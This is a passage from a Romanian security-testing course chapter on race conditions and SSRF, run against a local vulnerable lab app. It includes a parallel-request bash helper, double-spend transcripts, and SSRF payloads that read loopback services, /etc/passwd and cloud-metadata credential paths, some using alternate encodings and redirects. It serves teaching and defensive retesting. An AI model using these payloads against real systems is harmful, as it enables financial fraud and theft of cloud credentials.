<span class="image-caption">**Foto 4** — Două mașini la linia de sosire, la câțiva centimetri una de alta (antrenamentele NASCAR Sprint Cup, iunie 2008). La o cursă de condiții de cursă, „cine a ajuns primul” decide rezultatul, iar serverul fără sincronizare nu are niciun arbitru care să se uite la fotografia de la finiș. Sursa: Dave Hogg, Wikimedia Commons, licență CC BY 2.0 (https://commons.wikimedia.org/wiki/File:Photo_Finish.jpg).</span>

### 6.2 Uneltele: cereri paralele, controlate

Ca să testezi o cursă trebuie să trimiți cererile **simultan**, nu una după alta: un `for` simplu trimite cererile secvențial și nu deschide niciodată fereastra. Ai trei variante gratuite:

| Unealtă | Cum trimiți în paralel | Observații |
|---|---|---|
| `curl` + bash | procese în fundal (`&`) și `wait` | simplu, suficient pentru ferestre de zeci de milisecunde |
| Playwright / Node | `Promise.all([...])` cu `request.post` | ideal pentru teste de regresie în CI |
| Burp Suite Community | Repeater → grup de tab-uri → *Send group in parallel* | trimiterea „single-packet” reduce variația de rețea (tehnica publicată de James Kettle, PortSwigger, 2023) |

În laborator folosim helper-ele din `examples/s7/tools/s7_lib.sh`. Funcția `parallel` pornește N procese `curl` în fundal, așteaptă să termine toate și afișează codul și corpul fiecărui răspuns. Are o limită fixă de 10 cereri: este un test de **concurență**, nu un test de încărcare.

```bash
#!/usr/bin/env bash
# QualiAdept · Security Testing (OWASP) · Sesiunea 7 · helper-e pentru laboratoare (examples/s7/tools/s7_lib.sh)
# ⚖️ Doar pe laboratorul local FinPulse (BASE implicit http://localhost:3000). Necesită curl și jq.
BASE="${BASE:-http://localhost:3000}"

# api METODĂ CALE [JSON] [FILTRU_JQ]
#   trimite cererea cu tokenul din $TOKEN și afișează „HTTP <cod> <corp JSON compact>”
api() {
  local method="$1" path="$2" data="${3:-}" filter="${4:-.}" out code
  out=$(mktemp)
  local args=(-g -s -o "$out" -w '%{http_code}' -X "$method" "$BASE$path")
  [ -n "${TOKEN:-}" ] && args+=(-H "Authorization: Bearer $TOKEN")
  [ -n "$data" ] && args+=(-H 'Content-Type: application/json' -d "$data")
  code=$(curl "${args[@]}")
  printf 'HTTP %s ' "$code"
  jq -c "$filter" "$out" 2>/dev/null || cat "$out"
  echo
  rm -f "$out"
}

# parallel N CALE JSON [HEADER]
#   trimite N cereri POST identice SIMULTAN și afișează codul + corpul fiecăreia
#   (test de concurență, nu de încărcare: maximum 10 cereri)
parallel() {
  local n="$1" path="$2" data="$3" extra="${4:-}" dir i
  [ "$n" -le 10 ] || { echo 'maximum 10 cereri: test de concurență, nu test de încărcare'; return 1; }
  dir=$(mktemp -d)
  for i in $(seq 1 "$n"); do
    curl -s -o "$dir/$i.json" -w '%{http_code}' -X POST "$BASE$path" \
      -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
      ${extra:+-H "$extra"} -d "$data" > "$dir/$i.code" &
  done
  wait
  for i in $(seq 1 "$n"); do printf '#%s HTTP %s %s\n' "$i" "$(cat "$dir/$i.code")" "$(cat "$dir/$i.json")"; done
  rm -rf "$dir"
}

# preview URL  → GET /api/v1/link-preview?url=URL (orice rol); afișează doar câmpurile utile
preview() {
  api GET "/api/v1/link-preview?url=$1" '' \
    '{status, title, location, bodySnippet: (.bodySnippet // null | if . then .[0:110] else . end), redirects, error, message} | with_entries(select(.value != null))'
}

# webhook URL  → POST /api/v1/webhooks/test {"url": URL} (doar admin)
webhook() {
  api POST /api/v1/webhooks/test "{\"url\":\"$1\"}" \
    '{status, contentType, bodySnippet, error, message} | with_entries(select(.value != null))'
}
```

::: danger ⚖️ Doar pe medii autorizate
Testele de concurență pe un sistem real pot crea tranzacții reale, pot bloca conturi și pot declanșa alerte de fraudă. Le rulezi doar pe staging sau pe laborator, cu conturi de test, după ce ai anunțat echipa, cu cel mult câteva cereri simultane și cu un plan de curățare (resetarea datelor). Un script care trimite sute de cereri pe secundă nu mai este un test de cursă, este un test de încărcare neautorizat.
:::

### 6.3 Laborator: retrageri și cupoane în paralel

::: info 🧪 Laborator FinPulse: condiții de cursă, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ api GET /api/v1/wallet
HTTP 200 {"balance":100,"currency":"EUR"}


qa@finpulse-lab:~$ parallel 5 /api/v1/wallet/withdraw '{"amount":80}'
#1 HTTP 200 {"status":"ok","withdrawn":80,"balance":20}
#2 HTTP 200 {"status":"ok","withdrawn":80,"balance":-140}
#3 HTTP 200 {"status":"ok","withdrawn":80,"balance":-220}
#4 HTTP 200 {"status":"ok","withdrawn":80,"balance":-300}
#5 HTTP 200 {"status":"ok","withdrawn":80,"balance":-60}

qa@finpulse-lab:~$ api GET /api/v1/wallet
HTTP 200 {"balance":-300,"currency":"EUR"}


qa@finpulse-lab:~$ parallel 5 /api/v1/coupons/redeem '{"code":"WELCOME50"}'
#1 HTTP 200 {"message":"Coupon applied","credit":50,"balance":-250}
#2 HTTP 200 {"message":"Coupon applied","credit":50,"balance":-200}
#3 HTTP 200 {"message":"Coupon applied","credit":50,"balance":-100}
#4 HTTP 200 {"message":"Coupon applied","credit":50,"balance":-150}
#5 HTTP 200 {"message":"Coupon applied","credit":50,"balance":-50}

qa@finpulse-lab:~$ api GET /api/v1/wallet
HTTP 200 {"balance":-50,"currency":"EUR"}


qa@finpulse-lab:~$ lab_reset

qa@finpulse-lab:~$ api POST /api/v1/wallet/withdraw '{"amount":-500}'
HTTP 200 {"status":"ok","withdrawn":-500,"balance":600}


qa@finpulse-lab:~$ lab_reset

qa@finpulse-lab:~$ parallel 1 /api/v1/wallet/withdraw '{"amount":30}' \
  "Idempotency-Key: retry-0001"
#1 HTTP 200 {"status":"ok","withdrawn":30,"balance":70}

qa@finpulse-lab:~$ parallel 1 /api/v1/wallet/withdraw '{"amount":30}' \
  "Idempotency-Key: retry-0001"
#1 HTTP 200 {"status":"ok","withdrawn":30,"balance":40}

qa@finpulse-lab:~$ api GET /api/v1/wallet
HTTP 200 {"balance":40,"currency":"EUR"}
```

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ api GET /api/v1/wallet
HTTP 200 {"balance":100,"currency":"EUR"}


qa@finpulse-lab:~$ parallel 5 /api/v1/wallet/withdraw '{"amount":80}'
#1 HTTP 200 {"status":"ok","withdrawn":80,"balance":20}
#2 HTTP 409 {"error":"insufficient_funds","message":"Insufficient funds"}
#3 HTTP 409 {"error":"insufficient_funds","message":"Insufficient funds"}
#4 HTTP 409 {"error":"insufficient_funds","message":"Insufficient funds"}
#5 HTTP 409 {"error":"insufficient_funds","message":"Insufficient funds"}

qa@finpulse-lab:~$ api GET /api/v1/wallet
HTTP 200 {"balance":20,"currency":"EUR"}


qa@finpulse-lab:~$ parallel 5 /api/v1/coupons/redeem '{"code":"WELCOME50"}'
#1 HTTP 200 {"message":"Coupon applied","credit":50,"balance":70}
#2 HTTP 409 {"error":"already_redeemed","message":"Coupon already redeemed"}
#3 HTTP 409 {"error":"already_redeemed","message":"Coupon already redeemed"}
#4 HTTP 409 {"error":"already_redeemed","message":"Coupon already redeemed"}
#5 HTTP 409 {"error":"already_redeemed","message":"Coupon already redeemed"}

qa@finpulse-lab:~$ api GET /api/v1/wallet
HTTP 200 {"balance":70,"currency":"EUR"}


qa@finpulse-lab:~$ lab_reset

qa@finpulse-lab:~$ api POST /api/v1/wallet/withdraw '{"amount":-500}'
HTTP 400 {"error":"bad_request","message":"amount must be a positive number with at most
 2 decimals (max 10000)"}


qa@finpulse-lab:~$ lab_reset

qa@finpulse-lab:~$ parallel 1 /api/v1/wallet/withdraw '{"amount":30}' \
  "Idempotency-Key: retry-0001"
#1 HTTP 200 {"status":"ok","withdrawn":30,"balance":70}

qa@finpulse-lab:~$ parallel 1 /api/v1/wallet/withdraw '{"amount":30}' \
  "Idempotency-Key: retry-0001"
#1 HTTP 200 {"status":"ok","withdrawn":30,"balance":70}

qa@finpulse-lab:~$ api GET /api/v1/wallet
HTTP 200 {"balance":70,"currency":"EUR"}
```

- **Cinci retrageri simultane de 80 EUR:** în vulnerabil, în rularea CI citată toate cinci primesc `200`, iar soldul final este `-300` (= 100 − 5 × 80). Numerele `#1…#5` sunt ordinea în care au **pornit** cererile, iar câmpul `balance` din fiecare răspuns arată momentul în care cererea respectivă a **scris**: cererea cu `20` a scris prima, cea cu `-300` ultima. Cele două ordini nu coincid, iar valorile `balance` de pe fiecare rând diferă la fiecare rulare (suma lor finală, nu). În securizat, **exact una** primește `200` (`balance: 20`), celelalte patru `409 Insufficient funds`, iar soldul final este `20`; care dintre `#1…#5` câștigă diferă și ea de la o rulare la alta.
- **Cuponul `WELCOME50` aplicat de cinci ori simultan:** în vulnerabil, cuponul se aplică de cinci ori (fiecare cerere verifică „încă nefolosit”, apoi așteaptă): soldul urcă de la `-300` la `-50` (+5 × 50). În securizat, o singură aplicare (`credit: 50`, soldul `20` → `70`), celelalte patru primesc `409 Coupon already redeemed`.
- **Suma negativă** (`-500`): în vulnerabil, „retragerea” unei sume negative este un **depozit** (`balance: 600`). În securizat, `400 amount must be a positive number with at most 2 decimals (max 10000)`. Nu este o cursă, dar o testezi pe aceeași rută: validarea sumei este primul invariant al oricărei operații financiare.
- **Retry cu același `Idempotency-Key`:** în vulnerabil, header-ul este ignorat și retragerea se execută de două ori (soldul ajunge la `40`). În securizat, a doua cerere primește **același răspuns** ca prima (`withdrawn: 30`, `balance: 70`), iar soldul rămâne `70`. Serverul adaugă și header-ul `Idempotent-Replayed: true`, pe care helper-ul `parallel` nu îl afișează (arată doar codul și corpul); îl vezi cu `curl -i`.
:::

> 💡 Știai că? Valorile `balance` din răspunsurile paralele și ordinea lor diferă la fiecare rulare: depind de cât de repede pornesc procesele `curl`. Pe un runner CI lent, una dintre cele cinci cereri poate ajunge chiar după prima scriere și primi `409`. De aceea testul de cursă verifică **invariantul** (cel mult un succes, sold ≥ 0), nu un număr fix de succese în modul vulnerabil, și se repetă de 2–3 ori înainte de a declara „nu există cursă”.

### 6.4 Remedierea: operația atomică și cheia de idempotență

![Fig. 10 — Trei remedieri pentru TOCTOU: actualizare atomică, blocare, idempotență](/images/sessions/security-testing-owasp/sec_s7/fig10_atomic_idempotency.png)
<span class="image-caption">**Fig. 10** — Trei remedieri pentru TOCTOU: actualizare atomică, blocare, idempotență:</span>

- **Actualizarea atomică condiționată:** verificarea și scrierea devin o singură operație a bazei de date, de exemplu `UPDATE wallets SET balance = balance - :amount WHERE user_id = :id AND balance >= :amount`, urmată de verificarea numărului de rânduri modificate (0 → `409`). Nu mai există „între”.
- **Blocarea rândului** într-o tranzacție (`SELECT … FOR UPDATE`) sau o constrângere de unicitate (cheia `(user_id, coupon_code)` în tabela de aplicări: a doua inserare eșuează la nivel de bază de date).
- **Cheia de idempotență:** clientul trimite un `Idempotency-Key` unic per operație; serverul păstrează rezultatul primei execuții și îl returnează la orice reluare cu aceeași cheie. Protejează împotriva retry-urilor (rețea instabilă, dublu-click), nu împotriva a două operații **diferite** simultane, deci se combină cu actualizarea atomică.
- **Concluzia:** FinPulse securizat face rezervarea (scăderea soldului, marcarea cuponului) **înainte** de orice `await`, deci înainte de apelul lent către bancă. Într-un singur proces Node.js, codul fără `await` între verificare și scriere nu poate fi întrerupt; într-o aplicație cu mai multe instanțe, aceeași garanție o dă baza de date.

![Foto 5 — Turnichet la stația de metrou Slussen din Stockholm](/images/sessions/security-testing-owasp/photos/sec_s7_turnstile.jpg)
<span class="image-caption">**Foto 5** — Turnichet la stația de metrou Slussen din Stockholm. Turnichetul verifică biletul și lasă să treacă o singură persoană în aceeași mișcare: verificarea și acțiunea sunt atomice. Un turnichet „TOCTOU” ar valida biletul, ar aștepta o secundă și abia apoi s-ar roti, timp în care ar trece toată coada. Sursa: Leo Johannes, Wikimedia Commons, licență domeniu public (https://commons.wikimedia.org/wiki/File:Turnstile_in_Stockholm_Metro_station_in_Slussen-1.jpg).</span>

### 6.5 Testul de regresie Playwright

Testul din suita laboratorului (`security-tests/tests/s7/crypto-logic-ssrf.spec.ts`) trimite cele cinci cereri cu `Promise.all` și verifică invariantul complet, nu doar codurile:

```typescript
test('race: 5 parallel withdrawals of 80 from 100 → exactly one succeeds', async ({ lab, request, labMode }) => {
  knownVulnerability(labMode, 'A04 TOCTOU double spend');
  const h = await lab.as(USERS.alice);
  const results = await Promise.all(Array.from({ length: 5 }, () => request.post('/api/v1/wallet/withdraw', { headers: h, data: { amount: 80 } })));
  const statuses = results.map((r) => r.status()).sort();
  expect(statuses).toEqual([200, 409, 409, 409, 409]);
  expect(await (await request.get('/api/v1/wallet', { headers: h })).json()).toEqual({ balance: 20, currency: 'EUR' });
});
```

- `Promise.all` pornește toate cererile înainte de a aștepta vreun răspuns: asta deschide fereastra de cursă.
- Aserțiunea pe coduri, sortate, cere exact un `200` și patru `409`; a doua aserțiune verifică soldul final (`20`). Ambele sunt necesare: un server care răspunde `409` tuturor ar trece prima verificare și ar pica a doua.
- În proiectul `vulnerable`, testul este marcat `knownVulnerability(labMode, 'A04 TOCTOU double spend')` și eșuează „așteptat”; în proiectul `secure` trebuie să treacă la fiecare rulare.

::: warning 🐞 Raport de vulnerabilitate QualiAdept
**FP-SEC-703 – Condiție de cursă (TOCTOU) la `POST /api/v1/wallet/withdraw`: cereri simultane retrag de mai multe ori același sold**

| Câmp | Valoare |
|---|---|
| Clasificare | OWASP A04:2021 / A06:2025 Insecure Design · CWE-367 TOCTOU Race Condition · CWE-362 · WSTG-BUSL-04, WSTG-BUSL-05 · ASVS 5.0 V2 |
| Severitate | **6.0 Medium** · `CVSS:4.0/AV:N/AC:L/AT:P/PR:L/UI:N/VC:N/VI:H/VA:N/SC:N/SI:N/SA:N` |
| Prioritate propusă | **P1** – pierdere financiară directă; vezi nota de mai jos despre severitate vs. prioritate |
| Mediu | FinPulse 1.0.0 local, `FINPULSE_MODE=vulnerable`, `http://localhost:3000` |
| Cont folosit | `tenantA_user` (alice@alpha.finpulse.test), sold inițial 100,00 EUR |

**Pași de reproducere:**

1. `POST /__lab/reset`; autentifică-te ca Alice; `GET /api/v1/wallet` → `balance: 100`.
2. Trimite simultan 5 cereri `POST /api/v1/wallet/withdraw` cu `{"amount":80}` (`parallel 5 /api/v1/wallet/withdraw '{"amount":80}'` sau testul Playwright *race: 5 parallel withdrawals…*).
3. Numără răspunsurile `200` și citește soldul.

**Rezultat așteptat:** exact un `200` (`balance: 20`), patru `409 {"error":"insufficient_funds","message":"Insufficient funds"}`, sold final `20`.

**Rezultat obținut:** mai multe răspunsuri `200` (în rularea de laborator, toate cinci), sold final negativ (`-300`). Același tipar la `POST /coupons/redeem` (cuponul `WELCOME50` aplicat de mai multe ori).

**Impact:** un client retrage de mai multe ori aceiași bani (*double spend*); la cupoane, credit nelimitat. Exploatarea cere doar un script cu cereri paralele.

**Recomandare de remediere:** verificare și scriere într-o singură operație atomică (`UPDATE … WHERE balance >= :amount` + numărul de rânduri), rezervarea fondurilor înainte de apelul extern, constrângere de unicitate pentru aplicarea cupoanelor, `Idempotency-Key` obligatoriu pentru operațiile financiare, alertă pe sold negativ. Test de regresie în CI, rulat de mai multe ori.

**Retest:** în `FINPULSE_MODE=secure`: un `200`, patru `409`, sold `20`; cuponul se aplică o dată; retry-ul cu aceeași cheie nu dublează retragerea → **remediat (verificat)**.
:::

> 💡 Știai că? CVSS 4.0 tratează „trebuie câștigată o condiție de cursă” ca **Attack Requirements: Present** (`AT:P`), ceea ce coboară scorul la 6.0 Medium. Severitatea tehnică nu este însă prioritatea de business: o pierdere financiară directă, ușor de automatizat, merită **P1** chiar cu un scor Medium. Raportul QualiAdept are câmpuri separate pentru ambele tocmai ca să poți spune asta explicit, cu argumente, în loc să „umfli” vectorul CVSS.

::: info 🧪 Exercițiu de reflexie
Echipa propune ca remediere pentru FP-SEC-703 un rate limit: „maximum o retragere pe secundă per utilizator”. Explică de ce nu este suficient (gândește-te la doi utilizatori care împart același cont de firmă și la cereri trimise în aceeași milisecundă) și ce rol poate avea totuși rate limit-ul ca măsură complementară.
:::

## Capitolul 7: SSRF: serverul care face cereri în locul tău 📡

::: info 🧠 Perspectivă
În Sesiunea 1 ai desenat granițele de încredere ale FinPulse. Una dintre ele este aproape invizibilă: granița dintre **serverul aplicației** și **rețeaua internă** din jurul lui (baza de date, cache-ul, serviciile de administrare, serviciul de metadata al cloud-ului). Din Internet nu ajungi acolo. Dar serverul ajunge, iar dacă o funcționalitate îi cere să descarce un URL ales de utilizator, atacatorul poate „împrumuta” poziția serverului. Asta este **SSRF** (*Server-Side Request Forgery*, CWE-918): **A10:2021**, inclus în **A01:2025 Broken Access Control**, pentru că efectul este exact o încălcare a controlului de acces la rețea, și **API7:2023** în OWASP API Security Top 10.
:::

### 7.1 Unde apare SSRF și ce poate atinge

![Fig. 11 — Drumul unei cereri SSRF: de la atacator, prin FinPulse, în rețeaua internă](/images/sessions/security-testing-owasp/sec_s7/fig11_ssrf_path.png)
<span class="image-caption">**Fig. 11** — Drumul unei cereri SSRF: de la atacator, prin FinPulse, în rețeaua internă:</span>

- **(1)** Atacatorul, autentificat ca utilizator obișnuit, trimite un URL într-o funcționalitate legitimă: previzualizarea unui link, testul unui webhook, importul unui fișier „din URL”, avatarul încărcat de la o adresă, un export HTML → PDF care încarcă imagini.
- **(2)** Serverul FinPulse face cererea **din interiorul** rețelei, cu identitatea și accesul lui.
- **(3)** Ținte tipice: `127.0.0.1` (servicii de administrare ascultând doar local), rețelele private `10/8`, `172.16/12`, `192.168/16` (baze de date, Redis, Elasticsearch, panouri interne) și **`169.254.169.254`**, serviciul de metadata al cloud-ului, care dă credențialele temporare ale rolului mașinii.
- **(4)** Răspunsul se întoarce la atacator, complet (*SSRF clasic*, ca în FinPulse) sau doar ca diferență de timp sau de cod (*blind SSRF*).
- **Concluzia:** orice parametru care conține un URL, un hostname, un IP sau o cale către o resursă externă este un candidat SSRF și intră în Matricea Suprafeței de Atac din Sesiunea 1.

> 💡 Știai că? Serviciile de metadata au primit protecții tocmai din cauza SSRF. AWS **IMDSv2** cere întâi un token obținut cu o cerere `PUT` către `/latest/api/token` și apoi header-ul `X-aws-ec2-metadata-token` la fiecare citire; Google Cloud cere header-ul `Metadata-Flavor: Google`, iar Azure header-ul `Metadata: true`. Un SSRF care controlează doar URL-ul unei cereri `GET` nu le poate adăuga. Sunt apărări în adâncime foarte bune, dar nu înlocuiesc validarea destinației în aplicație: SSRF-ul atinge și restul rețelei interne, nu doar metadata.

### 7.2 Laboratorul SSRF al FinPulse, pe scurt

Laboratorul **nu iese niciodată în rețea**. Fișierul `lab/src/ssrf.js` conține un rezolvitor DNS fals: `localhost`, `localtest.me` și numele de tip `*.nip.io` cu IP încorporat se rezolvă pe loopback, `169.254.169.254` și `metadata.google.internal` duc la un serviciu de metadata **simulat** (`/__lab/metadata/...`, cheie falsă `ASIAFAKEFINPULSE0001`), rețelele private produc un timeout simulat, iar orice alt host primește o pagină „externă” generată local (*Example external page*). Ai deci un mediu realist în care poți face tot ce face un atacator, fără să atingi nimic din afara laptopului.

| Rută | Cine o poate apela | Ce face |
|---|---|---|
| `GET /api/v1/link-preview?url=` | orice utilizator autentificat | descarcă URL-ul și întoarce `status`, `title`, `bodySnippet` (≤ 400 caractere) |
| `POST /api/v1/webhooks/test` `{"url"}` | doar `admin` (în ambele moduri) | trimite o cerere de test către URL-ul webhook-ului și întoarce răspunsul |

### 7.3 Laborator: previzualizarea link-urilor

Helper-ul `preview` din `s7_lib.sh` apelează `GET /api/v1/link-preview?url=<URL>` cu tokenul Alicei și păstrează doar câmpurile utile (`status`, `title`, `location`, începutul lui `bodySnippet`, `redirects`, sau `error`/`message`).

::: info 🧪 Laborator FinPulse: SSRF prin link preview, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ preview 'https://example.com/'
HTTP 200 {"status":200,"title":"Example external page (example.com)","bodySnippet":"<!do
ctype html><html><head><title>Example external page (example.com)</title></head><body><h
1>example.com</h1>"}


qa@finpulse-lab:~$ preview 'http://127.0.0.1:3000/__lab/info'
HTTP 200 {"status":200,"bodySnippet":"{\"app\":\"FinPulse\",\"version\":\"1.0.0\",\"mode
\":\"vulnerable\"}"}


qa@finpulse-lab:~$ preview 'http://2130706433/__lab/info'
HTTP 200 {"status":200,"bodySnippet":"{\"app\":\"FinPulse\",\"version\":\"1.0.0\",\"mode
\":\"vulnerable\"}"}


qa@finpulse-lab:~$ preview 'http://[::ffff:127.0.0.1]/__lab/info'
HTTP 200 {"status":200,"bodySnippet":"{\"app\":\"FinPulse\",\"version\":\"1.0.0\",\"mode
\":\"vulnerable\"}"}


qa@finpulse-lab:~$ preview 'http://localtest.me/__lab/info'
HTTP 200 {"status":200,"bodySnippet":"{\"app\":\"FinPulse\",\"version\":\"1.0.0\",\"mode
\":\"vulnerable\"}"}


qa@finpulse-lab:~$ preview 'http://10.0.0.5/'
HTTP 502 {"error":"upstream_error","message":"connect ETIMEDOUT 10.0.0.5:80 (simulated i
nternal network)"}


qa@finpulse-lab:~$ preview 'file:///etc/passwd'
HTTP 200 {"status":200,"bodySnippet":"root:x:0:0:root:/root:/bin/bash\nfinpulse:x:1000:1
000:FinPulse Lab:/app:/bin/sh\n(simulated file – FinPulse lab)"}


qa@finpulse-lab:~$ preview \
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/finpulse-ec2-role'
HTTP 200 {"status":200,"bodySnippet":"{\"Code\":\"Success\",\"LastUpdated\":\"2026-12-08
T08:00:00Z\",\"Type\":\"AWS-HMAC\",\"AccessKeyId\":\"ASIAFAKEFINPULSE0001\","}


qa@finpulse-lab:~$ preview \
  'https://redirect.example/redirect?to=http://169.254.169.254/latest/meta-data/'
HTTP 200 {"status":200,"bodySnippet":"ami-id\nhostname\ninstance-id\niam/","redirects":[
"http://169.254.169.254/latest/meta-data/"]}
```

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ preview 'https://example.com/'
HTTP 200 {"status":200,"title":"Example external page (example.com)","bodySnippet":"<!do
ctype html><html><head><title>Example external page (example.com)</title></head><body><h
1>example.com</h1>"}


qa@finpulse-lab:~$ preview 'http://127.0.0.1:3000/__lab/info'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ preview 'http://2130706433/__lab/info'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ preview 'http://[::ffff:127.0.0.1]/__lab/info'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ preview 'http://localtest.me/__lab/info'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ preview 'http://10.0.0.5/'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ preview 'file:///etc/passwd'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ preview \
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/finpulse-ec2-role'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ preview \
  'https://redirect.example/redirect?to=http://169.254.169.254/latest/meta-data/'
HTTP 200 {"status":302,"location":"http://169.254.169.254/latest/meta-data/","bodySnippe
t":""}
```

- **Destinația externă** (`https://example.com/`): `200` cu titlul `Example external page (example.com)` în **ambele** moduri. Este testul pozitiv: remedierea nu blochează funcționalitatea legitimă.
- **Loopback în patru scrieri** (`127.0.0.1:3000`, `2130706433`, `[::ffff:127.0.0.1]`, `localtest.me`): în vulnerabil, toate patru ajung la laboratorul însuși și întorc `{"app":"FinPulse",…,"mode":"vulnerable"}`, adică serverul a citit o rută internă în numele Alicei. În securizat, toate patru primesc `400 {"error":"ssrf_blocked","message":"Destination not allowed"}`.
- **Rețea privată** (`10.0.0.5`): în vulnerabil, `502` cu `connect ETIMEDOUT 10.0.0.5:80 (simulated internal network)`. Chiar și o eroare este o informație: diferența dintre „timeout” și „connection refused” îi permite atacatorului să cartografieze rețeaua internă (*blind SSRF* / port scanning). În securizat, același `400`, înainte de orice conexiune.
- **`file:///etc/passwd`:** în vulnerabil, conținutul (simulat) al fișierului. Orice schemă în afară de `http`/`https` trebuie refuzată.
- **Metadata cloud direct** (`169.254.169.254/…/finpulse-ec2-role`): în vulnerabil, începutul JSON-ului cu `AccessKeyId: ASIAFAKEFINPULSE0001`. Acesta este momentul în care un SSRF devine compromiterea contului cloud (raportul FP-SEC-704).
- **Redirect** (`https://redirect.example/redirect?to=http://169.254.169.254/...`): în vulnerabil, serverul urmează redirect-ul `302` și citește lista de metadata (`ami-id`, `hostname`, `instance-id`, `iam/`); câmpul `redirects` arată drumul. În securizat, destinația inițială este publică și este permisă, dar redirect-ul **nu este urmat**: răspunsul are `status: 302` și `location`, fără conținutul intern.
:::

### 7.4 Aceeași adresă, scrisă în zece feluri

![Fig. 12 — Aceeași țintă internă, scrisă în moduri diferite: de ce filtrele pe text eșuează](/images/sessions/security-testing-owasp/sec_s7/fig12_ssrf_encodings.png)
<span class="image-caption">**Fig. 12** — Aceeași țintă internă, scrisă în moduri diferite: de ce filtrele pe text eșuează:</span>

- Toate scrierile din stânga ajung la **aceeași** adresă `127.0.0.1` după ce parserul de URL și rezolvitorul DNS își fac treaba: zecimal (`2130706433`), hexazecimal (`0x7f000001`), formă scurtă (`127.1`), IPv6 mapat (`[::ffff:127.0.0.1]`), `0.0.0.0`, nume DNS care se rezolvă pe loopback (`localtest.me`, `127.0.0.1.nip.io`).
- Un filtru care caută textul `localhost` sau `127.0.0.1` în URL le ratează pe aproape toate. Un filtru care **rezolvă** întâi numele și verifică **IP-ul rezultat** le prinde pe toate.
- Același lucru pentru metadata: `169.254.169.254`, `169.254.169.254.nip.io`, `metadata.google.internal`, `instance-data`.
- **Concluzia:** lista de payload-uri de retest pentru un „fix SSRF” conține mereu cel puțin o scriere alternativă, un nume DNS, un redirect și o schemă non-HTTP. Provocările 9.13 (`sec-s7-7`) și 9.14 (`sec-s7-10`) exersează exact alegerea lor.

| Categorie | Payload de detecție (doar pe laborator) | Ce dovedește |
|---|---|---|
| Loopback direct | `http://127.0.0.1:3000/__lab/info` | serverul citește servicii locale |
| Scriere alternativă | `http://2130706433/`, `http://0x7f000001/`, `http://127.1/`, `http://[::1]/` | filtrul pe text este ocolit |
| Nume DNS spre intern | `http://localtest.me/`, `http://169.254.169.254.nip.io/` | verificarea nu se face pe IP-ul rezolvat |
| Metadata cloud | `http://169.254.169.254/latest/meta-data/iam/security-credentials/` | expunerea credențialelor rolului |
| Rețea privată | `http://10.0.0.5/`, `http://192.168.0.10/` | cartografierea rețelei interne |
| Redirect | URL public care răspunde `302` spre o țintă internă | redirect-urile sunt urmate fără reverificare |
| Schemă | `file:///etc/passwd`, `gopher://`, `dict://` | lipsa allowlist-ului de scheme |
| Credențiale în URL | `http://user:pass@example.com/` | parserul acceptă componente care pot păcăli validarea |

### 7.5 Laborator: webhook-ul de test și credențialele cloud

::: info 🧪 Laborator FinPulse: SSRF prin webhook, vulnerabil vs. securizat
```console
qa@finpulse-lab:~$ ADMIN=$(login admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ TOKEN=$ADMIN webhook 'http://169.254.169.254/latest/meta-data/'
HTTP 200 {"status":200,"contentType":"text/plain; charset=utf-8","bodySnippet":"ami-id\n
hostname\ninstance-id\niam/"}


qa@finpulse-lab:~$ TOKEN=$ADMIN webhook \
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/'
HTTP 200 {"status":200,"contentType":"text/plain; charset=utf-8","bodySnippet":"finpulse
-ec2-role"}


qa@finpulse-lab:~$ TOKEN=$ADMIN webhook \
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/finpulse-ec2-role'
HTTP 200 {"status":200,"contentType":"application/json; charset=utf-8","bodySnippet":"{\
"Code\":\"Success\",\"LastUpdated\":\"2026-12-08T08:00:00Z\",\"Type\":\"AWS-HMAC\",\"Acc
essKeyId\":\"ASIAFAKEFINPULSE0001\",\"SecretAccessKey\":\"FAKE/finpulse/lab/only/0000000
000000000000\",\"Token\":\"FAKE-SESSION-TOKEN-FINPULSE-LAB\",\"Expiration\":\"2026-12-31
T23:59:59Z\"}"}


qa@finpulse-lab:~$ webhook 'http://169.254.169.254/latest/meta-data/'
HTTP 403 {"error":"forbidden","message":"Insufficient permissions"}
```

Aceleași cereri pe modul securizat:

```console
qa@finpulse-lab:~$ ADMIN=$(login admin@alpha.finpulse.test 'Admin#2026')

qa@finpulse-lab:~$ TOKEN=$(login alice@alpha.finpulse.test 'Alpha#2026')

qa@finpulse-lab:~$ TOKEN=$ADMIN webhook 'http://169.254.169.254/latest/meta-data/'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ TOKEN=$ADMIN webhook \
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ TOKEN=$ADMIN webhook \
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/finpulse-ec2-role'
HTTP 400 {"error":"ssrf_blocked","message":"Destination not allowed"}


qa@finpulse-lab:~$ webhook 'http://169.254.169.254/latest/meta-data/'
HTTP 403 {"error":"forbidden","message":"Insufficient permissions"}
```

